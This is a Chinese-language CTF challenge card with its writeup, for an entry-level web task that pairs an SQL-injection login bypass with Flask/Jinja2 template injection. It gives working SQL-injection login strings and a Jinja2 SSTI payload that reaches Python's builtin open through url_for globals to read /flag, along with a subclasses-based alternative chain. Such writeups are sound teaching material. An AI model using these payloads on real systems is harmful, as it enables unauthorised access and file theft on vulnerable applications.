* **题目名称：** 公告渲染工坊

* **题目类型：** WEB

* **题目难度：** 入门

* **出题人：** fearless123

* **考点：**

1. SQL 注入(登录万能密码)
3. Flask SSTI(Jinja2)

* **描述：**

运维平台的公告(MOTD)模板渲染服务,登录后可渲染公告模板,渲染结果实时回显;平台已接入人机验证,登录需图片验证码,每次渲染需滑块验证

* **flag：** 动态FLAG

* **Writeup：**

登录有图片验证码防爆破,但账号接口存在 SQL 注入,万能密码直接进:

```
username: admin' --            (任意密码)
password: ' OR '1'='1' --   (任意用户名,两种形态均可)
```

登录后是公告渲染页,每次提交渲染都要先过一次滑块验证(一次性 token,提交即作废)。模板框就是 SSTI 入口,先试回显:

```
{{7*7}}    -> 49
```

Flask 上下文里有 `url_for`,经 `__globals__` 到 `__builtins__` 的 `open` 直接读 flag:

```
{{ url_for.__globals__['__builtins__']['open']('/flag').read() }}
```

备选链(不依赖 Flask 上下文):`().__class__.__bases__[0].__subclasses__()`
